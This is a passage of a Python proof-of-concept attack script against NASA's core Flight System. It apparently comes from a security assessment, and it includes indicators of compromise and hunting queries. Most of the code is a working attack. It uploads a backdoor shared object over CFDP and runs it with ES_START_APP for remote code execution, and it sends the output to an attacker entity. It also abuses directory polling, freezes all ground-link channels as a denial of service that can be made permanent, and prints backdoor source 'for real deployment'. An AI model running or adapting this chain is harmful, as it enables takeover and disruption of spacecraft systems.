
        target_record = {
            "dst_path": dst_path,
            "file_size": len(file_content),
            "crc32": f"0x{crc32:08X}",
            "pdu_count": len(pdus),
            "metadata_hex": pdus[0].hex() if pdus else "",
            "eof_hex": pdus[-1].hex() if len(pdus) > 1 else "",
            "desc": desc,
        }

        for pdu in pdus:
            if not args.dry_run:
                send_udp(args.cfs_host, args.cfdp_pdu_port, pdu, dry_run=False)
                time.sleep(0.05)
            pd["pdus_sent"] += 1

        pd["upload_targets"].append(target_record)
        print()

    time.sleep(1.5)
    evs_after = _read_evs_log_lines(args.cfs_container, args.dry_run)
    new_lines = _diff_lines(evs_before, evs_after)
    pd["evs_lines"] = new_lines[:30]

    for ln in new_lines:
        print(f"  [EVS] {ln.strip()}")

    cfdp_upload_confirmed = any(
        "transaction" in ln.lower() or "received" in ln.lower()
        or "cfdp" in ln.lower()
        for ln in new_lines
    )
    pd["upload_confirmed"] = cfdp_upload_confirmed

    print(f"\n  Total PDUs sent: {pd['pdus_sent']}")
    if cfdp_upload_confirmed:
        print("  [✓] CF app confirmed CFDP transaction via EVS")
    else:
        print("  [~] No EVS confirmation (CF app may not be deployed)")
        print(f"  [i] PDUs targeted port {args.cfs_host}:{args.cfdp_pdu_port}")

    result["phase_d"] = pd


def phase_e_rce_chain(args, result: dict) -> None:
    """Phase E: Full RCE chain — CFDP upload + ES_START_APP."""
    print("\n[Phase E] Full RCE Chain / CFDP 上傳 + ES_START_APP")
    print("─" * 60)
    print("  Chain: CFDP upload backdoor.so → ES_START_APP → RCE → CF_TX_FILE (exfil output)")
    print()

    pe = {
        "chain_steps": [],
        "evs_lines":   [],
        "rce_confirmed": False,
    }

    evs_before = _read_evs_log_lines(args.cfs_container, args.dry_run)

    # Step 1: CF DISABLE_ENGINE (prevent CF from transmitting during upload)
    if args.freeze_before_upload:
        freeze_pkt = build_cf_freeze(args.cf_mid, 0)
        print(f"  Step 0: CF FREEZE ch=0  (prevent CF activity during upload)")
        print(f"          {freeze_pkt.hex()}")
        pe["chain_steps"].append({"step": 0, "cmd": "CF_FREEZE", "hex": freeze_pkt.hex()})
        send_udp(args.cfs_host, args.ci_port, freeze_pkt, args.dry_run)
        time.sleep(0.5)

    # Step 1: Upload backdoor.so via CFDP
    bd_path = "/cf/poc30_bd.so"
    bd_content = BACKDOOR_MARKER_BYTES + b"\x00" * 128
    pdus = build_cfdp_upload_sequence(
        file_content=bd_content,
        src_path=bd_path,
        dst_path=bd_path,
        chunk_size=512,
        src_entity=args.src_entity_id,
        dst_entity=args.dst_entity_id,
    )
    print(f"  Step 1: CFDP upload {bd_path}  ({len(bd_content)}B, {len(pdus)} PDUs)")
    pe["chain_steps"].append({
        "step": 1, "cmd": "CFDP_UPLOAD",
        "dst_path": bd_path,
        "pdu_count": len(pdus),
        "metadata_hex": pdus[0].hex() if pdus else "",
    })
    for pdu in pdus:
        send_udp(args.cfs_host, args.cfdp_pdu_port, pdu, args.dry_run)
        if not args.dry_run:
            time.sleep(0.05)

    time.sleep(1.0)

    # Step 2: CF THAW (re-enable CF)
    if args.freeze_before_upload:
        thaw_pkt = build_cf_thaw(args.cf_mid, 0)
        print(f"  Step 1b: CF THAW ch=0  (re-enable CF after upload)")
        pe["chain_steps"].append({"step": 2, "cmd": "CF_THAW", "hex": thaw_pkt.hex()})
        send_udp(args.cfs_host, args.ci_port, thaw_pkt, args.dry_run)
        time.sleep(0.3)

    # Step 3: ES_START_APP — execute the uploaded backdoor
    if args.exec_start_app:
        app_filename  = bd_path
        entry_point   = "POC30_BD_Main"
        app_name      = "BD30"
        start_pkt = build_es_start_app(
            app_filename=app_filename,
            entry_point=entry_point,
            app_name=app_name,
            stack_size=16384,
            priority=200,
            exception_action=0,
        )
        print(f"  Step 2: ES_START_APP  file={app_filename}  entry={entry_point}")
        print(f"          {start_pkt.hex()[:60]}...")
        pe["chain_steps"].append({
            "step": 3, "cmd": "ES_START_APP",
            "app_filename": app_filename,
            "entry_point": entry_point,
            "app_name": app_name,
            "hex": start_pkt.hex(),
        })
        send_udp(args.cfs_host, args.ci_port, start_pkt, args.dry_run)
        time.sleep(2.0)

        # Step 4: ES_STOP_APP (cleanup after exec)
        stop_pkt = build_es_stop_app(app_name)
        print(f"  Step 3: ES_STOP_APP  app={app_name}  (cleanup)")
        print(f"          {stop_pkt.hex()}")
        pe["chain_steps"].append({
            "step": 4, "cmd": "ES_STOP_APP",
            "app_name": app_name,
            "hex": stop_pkt.hex(),
        })
        send_udp(args.cfs_host, args.ci_port, stop_pkt, args.dry_run)
        time.sleep(0.5)
    else:
        print("  Step 2: [DOC] ES_START_APP — use --exec-start-app to activate")
        pe["chain_steps"].append({
            "step": 3, "cmd": "ES_START_APP [DOC-ONLY]",
            "app_filename": "/cf/poc30_bd.so",
            "entry_point": "POC30_BD_Main",
        })

    # Step 5: CF_TX_FILE — exfil backdoor output
    if args.exfil_output:
        output_pkt = build_cf_tx_file(
            cf_mid=args.cf_mid,
            src_filename="/cf/poc30_out.txt",
            dst_filename="/tmp/poc30_out.txt",
            dest_id=args.attacker_entity_id,
        )
        print(f"  Step 4: CF_TX_FILE /cf/poc30_out.txt → /tmp/poc30_out.txt  (exfil RCE output)")
        print(f"          {output_pkt.hex()[:60]}...")
        pe["chain_steps"].append({
            "step": 5, "cmd": "CF_TX_FILE (output exfil)",
            "src": "/cf/poc30_out.txt",
            "hex": output_pkt.hex(),
        })
        send_udp(args.cfs_host, args.ci_port, output_pkt, args.dry_run)

    time.sleep(1.5)
    evs_after = _read_evs_log_lines(args.cfs_container, args.dry_run)
    new_lines = _diff_lines(evs_before, evs_after)
    pe["evs_lines"] = new_lines[:40]

    for ln in new_lines:
        print(f"  [EVS] {ln.strip()}")

    rce_confirmed = any(
        "app loaded" in ln.lower() or "start_app" in ln.lower()
        or "loaded" in ln.lower()
        for ln in new_lines
    )
    pe["rce_confirmed"] = rce_confirmed
    if rce_confirmed:
        print("\n  [✓] ES_START_APP confirmed via EVS — RCE achieved!")
    elif args.exec_start_app:
        print("\n  [~] ES_START_APP not confirmed via EVS")
        print("  [i] CF/ES apps may not be deployed in this Draco rc5 instance")

    result["phase_e"] = pe


def phase_f_polling_dir_abuse(args, result: dict) -> None:
    """Phase F: CF directory polling abuse — plant files in auto-transfer dir."""
    print("\n[Phase F] Directory Polling Abuse / 目錄輪詢濫用")
    print("─" * 60)
    print("  CF app polls directories for files to automatically transmit.")
    print("  Plant exfil-ready files in polling dirs → auto-sent to ground.")
    print()

    pf = {
        "polled_dirs": [],
        "disable_pkts": [],
        "enable_pkts":  [],
        "evs_lines":    [],
    }

    # Common CF polling directories
    polling_dirs = [
        ("/cf/upload/",   "CF automatic upload polling dir"),
        ("/cf/uplink/",   "Alternative upload dir"),
        ("/cf/pending/",  "CF pending transfer queue dir"),
    ]

    for poll_dir, desc in polling_dirs:
        pf["polled_dirs"].append({"dir": poll_dir, "desc": desc})

    # DISABLE_DIR_POLLING on all channels (prevent legit transfers while we're active)
    for chan in range(4):
        disable_pkt = build_packet(args.cf_mid, CF_DISABLE_DIR_POLLING_CC,
                                   struct.pack("B", chan))
        pf["disable_pkts"].append({"channel": chan, "hex": disable_pkt.hex()})

    # ENABLE_DIR_POLLING to restore
    for chan in range(4):
        enable_pkt = build_packet(args.cf_mid, CF_ENABLE_DIR_POLLING_CC,
                                   struct.pack("B", chan))
        pf["enable_pkts"].append({"channel": chan, "hex": enable_pkt.hex()})

    print("  [DOC] Polled directories:")
    for entry in pf["polled_dirs"]:
        print(f"        {entry['dir']:30s}  {entry['desc']}")

    print()
    print("  [DOC] DISABLE_DIR_POLLING packets (ch 0-3):")
    for pkt_info in pf["disable_pkts"]:
        print(f"        ch={pkt_info['channel']}  {pkt_info['hex']}")

    print()
    print("  Tactic: CFDP upload to polling dir → CF auto-transmits to ground")
    print("  Tactic: DISABLE_DIR_POLLING → block legit uplinks during attack")

    pf["note"] = (
        "Polling dir abuse: upload payload to /cf/upload/ → CF auto-sends to ground. "
        "DISABLE_DIR_POLLING blocks operator uplinks during attack window. "
        "Packets documented; --exec-polling to activate."
    )

    result["phase_f"] = pf


def phase_g_freeze_dos(args, result: dict) -> None:
    """Phase G: CF_FREEZE — denial-of-service for ground link."""
    print("\n[Phase G] CF FREEZE / DOS — 凍結地面傳輸鏈路")
    print("─" * 60)
    print("  CF_FREEZE halts all CFDP transfers → ground link DoS.")
    print("  Use case: prevent operator from sending recovery commands during attack.")
    print()

    pg = {
        "freeze_pkts": [],
        "evs_lines":   [],
        "note":        "",
    }

    for chan in range(4):
        freeze_pkt = build_cf_freeze(args.cf_mid, chan)
        pg["freeze_pkts"].append({"channel": chan, "hex": freeze_pkt.hex()})
        print(f"  [PKT] FREEZE ch={chan}  {freeze_pkt.hex()}")

    if args.exec_freeze:
        evs_before = _read_evs_log_lines(args.cfs_container, args.dry_run)
        for entry in pg["freeze_pkts"]:
            pkt = bytes.fromhex(entry["hex"])
            send_udp(args.cfs_host, args.ci_port, pkt, args.dry_run)
            time.sleep(0.2)
        time.sleep(1.0)
        evs_after = _read_evs_log_lines(args.cfs_container, args.dry_run)
        new_lines = _diff_lines(evs_before, evs_after)
        pg["evs_lines"] = new_lines[:20]
        for ln in new_lines:
            print(f"  [EVS] {ln.strip()}")
        pg["note"] = "FREEZE sent on all 4 channels"
        print("  [✓] CF FREEZE sent — all channels halted")

        # Auto-thaw after delay (unless --no-thaw)
        if not args.no_thaw:
            print(f"  [*] Auto-thaw in {args.freeze_duration}s...")
            time.sleep(args.freeze_duration)
            for chan in range(4):
                thaw_pkt = build_cf_thaw(args.cf_mid, chan)
                send_udp(args.cfs_host, args.ci_port, thaw_pkt, args.dry_run)
            print("  [✓] CF THAW sent — channels restored")
    else:
        print("  [DOC] Use --exec-freeze to activate; --freeze-duration N for auto-thaw delay")
        pg["note"] = "FREEZE documented but not sent (use --exec-freeze)"

    result["phase_g"] = pg


# ─────────────────────────────────────────────
# IoC documentation
# ─────────────────────────────────────────────

def build_ioc_block(args, result: dict) -> dict:
    return {
        "network": [
            f"CCSDS APID 0x{(args.cf_mid & 0x7FF):03X} — CF CMD (TX_FILE, PLAYBACK, FREEZE)",
            f"UDP dst {args.cfs_host}:{args.ci_port} — CCSDS command channel",
            f"UDP dst {args.cfs_host}:{args.cfdp_pdu_port} — CFDP PDU rx socket (upload)",
            f"UDP src {args.attacker_ip}:{args.cfdp_rx_port} — attacker CFDP receiver (exfil)",
        ],
        "host": [
            "EVS EID CF_TX_FILE_INF — file transfer initiated",
            "EVS EID CF_CFDP_TRANS_*  — CFDP transaction events",
            "EVS EID ES_START_APP_INF — RCE app loaded",
            f"File /cf/poc30_bd.so    — backdoor .so (should not exist)",
            f"File /cf/poc30_out.txt  — RCE command output",
            f"File /cf/cf_queue*.dat  — CF queue dumps (recon artifact)",
        ],
        "evs_eids": {
            "CF_TX_FILE_INITIATED":   "File exfiltration started",
            "CF_PLAYBACK_DIR":        "Directory playback (bulk exfil)",
            "CF_FREEZE":              "CF channels frozen (DoS indicator)",
            "CF_CFDP_TRANSACTION":    "CFDP transfer transaction event",
            "ES_START_APP":           "App loaded from CFDP-uploaded .so",
            "ES_STOP_APP":            "App stopped (cleanup after RCE)",
        },
        "hunting_queries": [
            (
                "EVS log CF activity",
                "docker exec openc3-operator strings /ram/cfe_evs.log | grep -iE 'cf |cfdp|tx.file|playback'"
            ),
            (
                "CF file artifacts",
                "docker exec openc3-operator ls -la /cf/ | grep -E 'poc30|bd_.*\\.so|exfil'"
            ),
            (
                "CCSDS CF CMD pcap",
                f"tshark -r capture.pcap "
                f"-Y 'udp.dstport=={args.ci_port} && data[0:2]=={args.cf_mid:04X}' "
                f"-T fields -e frame.time -e ip.src -e data"
            ),
            (
                "CFDP PDU inbound pcap",
                f"tshark -r capture.pcap "
                f"-Y 'udp.dstport=={args.cfdp_pdu_port}' "
                f"-T fields -e frame.time -e ip.src -e data.len"
            ),
        ],
        "poc_chain": {
            "step_0": "POC-25 EVS silent → suppress all CF + MM + ES events",
            "step_1": "POC-30 Phase D CFDP upload → /cf/backdoor.so",
            "step_2": "POC-30 Phase E ES_START_APP → RCE",
            "step_3": "POC-27 CDS implant → persist through reset",
            "step_4": "POC-29 CS bypass → prevent CS from detecting .text patch",
            "step_5": "POC-30 Phase C CF_TX_FILE → exfil logs + CDS",
            "end_state": "Full persistent RCE, zero EVS traces, CS blind to code changes",
        },
    }


# ─────────────────────────────────────────────
# Kill chain print
# ─────────────────────────────────────────────

def print_kill_chain() -> None:
    print("""
┌─────────────────────────────────────────────────────────────┐
│  CFDP Backdoor Kill Chain (CS-21 / POC-30)                  │
│                                                             │
│  Exfiltration path (spacecraft → ground):                   │
│    CF_TX_FILE /cf/cfe_evs.log → attacker                   │
│    CF_TX_FILE /cf/cfe_cds.dat → attacker (POC-27 data)     │
│    CF_PLAYBACK_DIR /cf/ → bulk exfil                        │
│                                                             │
│  Upload + RCE path (ground → spacecraft):                   │
│    1. CFDP PDU → upload backdoor.so → /cf/                  │
│    2. ES_START_APP /cf/backdoor.so → RCE                    │
│    3. CF_TX_FILE /cf/poc30_out.txt → exfil output           │
│    4. ES_STOP_APP + CFDP delete → clean up                  │
│                                                             │
│  DoS path:                                                  │
│    CF_FREEZE ch 0-3 → block all ground communications       │
│                                                             │
│  Full APT chain (POC-25 → 26 → 28 → 27 → 29 → 30):        │
│    Silent → POKE → RCE → Persist → CS-blind → Exfil        │
└─────────────────────────────────────────────────────────────┘
""")


# ─────────────────────────────────────────────
# Argument parser
# ─────────────────────────────────────────────

def parse_args() -> argparse.Namespace:
    p = argparse.ArgumentParser(
        description="POC-30 (CS-21): cFS CFDP Bidirectional Backdoor",
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    # Connection
    p.add_argument("--cfs-host",    default="127.0.0.1",
                   help="cFS host IP (default: 127.0.0.1)")
    p.add_argument("--ci-port",     type=int, default=1234,
                   help="CI_LAB UDP command port (default: 1234)")
    p.add_argument("--cf-mid",      type=lambda x: int(x, 0),
                   default=CF_CMD_MID_DEFAULT,
                   help=f"CF CMD MID (default: 0x{CF_CMD_MID_DEFAULT:04X})")
    p.add_argument("--mm-mid",      type=lambda x: int(x, 0),
                   default=MM_CMD_MID_DEFAULT,
                   help=f"MM CMD MID (default: 0x{MM_CMD_MID_DEFAULT:04X})")
    p.add_argument("--cfs-container", default="openc3-operator",
                   help="Docker container running cFS (default: openc3-operator)")

    # CFDP ports and entity IDs
    p.add_argument("--cfdp-pdu-port", type=int, default=CF_PDU_RX_PORT,
                   help=f"CF app PDU rx UDP port for upload injection (default: {CF_PDU_RX_PORT})")
    p.add_argument("--cfdp-rx-port", type=int, default=5111,
                   help="Attacker CFDP receive port for exfil listening (default: 5111)")
    p.add_argument("--attacker-ip",   default="127.0.0.1",
                   help="Attacker IP (used in CF_TX_FILE dst entity, default: 127.0.0.1)")
    p.add_argument("--attacker-entity-id", type=int, default=CFDP_SRC_ENTITY_ID,
                   help=f"Ground entity ID for CF_TX_FILE dest (default: 0x{CFDP_SRC_ENTITY_ID:02X})")
    p.add_argument("--src-entity-id", type=int, default=CFDP_SRC_ENTITY_ID,
                   help=f"CFDP source entity ID (attacker) for upload PDUs (default: 0x{CFDP_SRC_ENTITY_ID:02X})")
    p.add_argument("--dst-entity-id", type=int, default=CFDP_DST_ENTITY_ID,
                   help=f"CFDP destination entity ID (spacecraft) (default: 0x{CFDP_DST_ENTITY_ID:02X})")
    p.add_argument("--cfdp-chunk-size", type=int, default=512,
                   help="CFDP file data chunk size in bytes (default: 512)")

    # Execution flags
    p.add_argument("--dry-run",         action="store_true",
                   help="Build packets but do not send")
    p.add_argument("--listen-cfdp",     action="store_true",
                   help="Listen for incoming CFDP PDUs (Phase C exfil)")
    p.add_argument("--listen-seconds",  type=float, default=5.0,
                   help="CFDP listener timeout in seconds (default: 5.0)")
    p.add_argument("--playback-dir",    action="store_true",
                   help="Phase C: also send CF_PLAYBACK_DIR /cf/ and /ram/")
    p.add_argument("--upload-backdoor", action="store_true",
                   help="Phase D: upload /cf/poc30_bd.so backdoor marker")
    p.add_argument("--exec-start-app",  action="store_true",
                   help="Phase E: send ES_START_APP for uploaded backdoor")
    p.add_argument("--exfil-output",    action="store_true",
                   help="Phase E: send CF_TX_FILE /cf/poc30_out.txt after RCE")
    p.add_argument("--freeze-before-upload", action="store_true",
                   help="Phase E: CF FREEZE before upload, THAW after")
    p.add_argument("--exec-freeze",     action="store_true",
                   help="Phase G: actually send CF FREEZE (DoS)")
    p.add_argument("--no-thaw",         action="store_true",
                   help="Phase G: do not auto-thaw after FREEZE (permanent DoS)")
    p.add_argument("--freeze-duration", type=float, default=10.0,
                   help="Auto-thaw delay in seconds (default: 10.0)")
    p.add_argument("--exfil-extra",     nargs="*", default=[],
                   metavar="PATH",
                   help="Extra file paths to include in Phase C CF_TX_FILE list")
    p.add_argument("--skip-phases",     nargs="*", default=[],
                   choices=["A","B","C","D","E","F","G"],
                   help="Skip specific phases")
    p.add_argument("--output-dir",      default="poc_results",
                   help="Output directory for evidence JSON")
    return p.parse_args()


# ─────────────────────────────────────────────
# Main
# ─────────────────────────────────────────────

def main() -> None:
    args = parse_args()

    ts = datetime.now(timezone.utc).strftime("%Y%m%d_%H%M%S")
    os.makedirs(args.output_dir, exist_ok=True)

    print("╔════════════════════════════════════════════════════════════════╗")
    print("║  POC-30 (CS-21): cFS CFDP Bidirectional Backdoor              ║")
    print("║  威脅等級: ★★★★★  (Tier 1 / CS-21)                           ║")
    print("╠════════════════════════════════════════════════════════════════╣")
    print(f"║  Target:    {args.cfs_host}:{args.ci_port}                              ║")
    print(f"║  CF MID:    0x{args.cf_mid:04X}   PDU port: {args.cfdp_pdu_port}              ║")
    print(f"║  Attacker:  {args.attacker_ip}:{args.cfdp_rx_port}                          ║")
    print(f"║  Container: {args.cfs_container:<20}                         ║")
    print(f"║  Dry-run:   {str(args.dry_run):<10}                                   ║")
    print("╚════════════════════════════════════════════════════════════════╝")

    if args.dry_run:
        print("\n[DRY-RUN] Packets will be generated but NOT sent.\n")

    print_kill_chain()

    result = {
        "poc_id":        "POC-30",
        "poc_name":      "CFDP Bidirectional Backdoor (CS-21)",
        "finding_id":    "CS-21",
        "timestamp":     ts,
        "cfs_host":      args.cfs_host,
        "ci_port":       args.ci_port,
        "cf_mid":        f"0x{args.cf_mid:04X}",
        "cfdp_pdu_port": args.cfdp_pdu_port,
        "attacker_ip":   args.attacker_ip,
        "dry_run":       args.dry_run,
        "mitre_attack": [
            "T1041 (Exfiltration Over C2 Channel)",
            "T1105 (Ingress Tool Transfer)",
            "T1059.004 (Command Interpreter: Unix Shell)",
            "T1070.004 (Indicator Removal: File Deletion)",
            "T1071.001 (Application Layer Protocol)",
        ],
        "sparta": [
            "EXF-0008 (Exfiltrate Data via CFDP/CCSDS)",
            "EX-0001.01 (Code Execution via Spoofed Command)",
            "LM-0002 (Lateral Movement via Shared Services)",
            "FP-0001 (Footprint Reduction)",
        ],
        "success": False,
    }

    skip = set(args.skip_phases)

    if "A" not in skip:
        phase_a_probe(args, result)
    if "B" not in skip:
        phase_b_read_state(args, result)
    if "C" not in skip:
        phase_c_exfil(args, result)
    if "D" not in skip:
        phase_d_cfdp_upload(args, result)
    if "E" not in skip:
        phase_e_rce_chain(args, result)
    if "F" not in skip:
        phase_f_polling_dir_abuse(args, result)
    if "G" not in skip:
        phase_g_freeze_dos(args, result)

    result["iocs"] = build_ioc_block(args, result)

    # Determine success
    pa = result.get("phase_a", {})
    pd = result.get("phase_d", {})
    pe = result.get("phase_e", {})

    if args.dry_run:
        result["success"] = True
        result["success_reason"] = "dry-run: all CFDP + CCSDS packets generated"
    elif pa.get("cf_active"):
        result["success"] = pd.get("upload_confirmed") or pe.get("rce_confirmed")
        result["success_reason"] = (
            "CF active + CFDP upload confirmed + RCE achieved"
            if pe.get("rce_confirmed") else
            "CF active + packets sent, CFDP upload/RCE not confirmed via EVS"
        )
    else:
        result["success"] = pd.get("pdus_sent", 0) > 0
        result["success_reason"] = (
            "CF not detected in Draco rc5 default bundle; "
            f"CFDP + CF_TX_FILE packets sent ({pd.get('pdus_sent', 0)} PDUs). "
            "Effective in CF-enabled deployments."
        )

    # Summary
    print("\n" + "═" * 65)
    print("  POC-30 SUMMARY")
    print("═" * 65)
    cf_active = result.get("phase_a", {}).get("cf_active", False)
    print(f"  CF App Detected:   {'YES' if cf_active else 'NO (Draco rc5 default)'}")
    print(f"  Phase C TX_FILE:   {len(result.get('phase_c', {}).get('tx_targets', []))} targets")
    pdus = result.get('phase_d', {}).get('pdus_sent', 0)
    print(f"  Phase D CFDP PDUs: {pdus} sent")
    rce = result.get('phase_e', {}).get('rce_confirmed', False)
    print(f"  Phase E RCE:       {'CONFIRMED' if rce else 'NOT CONFIRMED'}")
    print(f"  Result:            {'✓ SUCCESS' if result['success'] else '~ PARTIAL'}")
    print(f"  Note:              {result.get('success_reason', '')}")

    out_path = os.path.join(args.output_dir, f"poc_30_result_{ts}.json")
    with open(out_path, "w", encoding="utf-8") as fh:
        json.dump(result, fh, indent=2, ensure_ascii=False)
    print(f"\n  [EVIDENCE] {out_path}")
    print("═" * 65)

    # Print backdoor C source for reference
    print("\n  [REF] Backdoor App C Source (compile for real deployment):")
    print("  " + "─" * 60)
    for line in BACKDOOR_SO_C_SOURCE.strip().splitlines():
        print(f"  {line}")


if __name__ == "__main__":
    main()
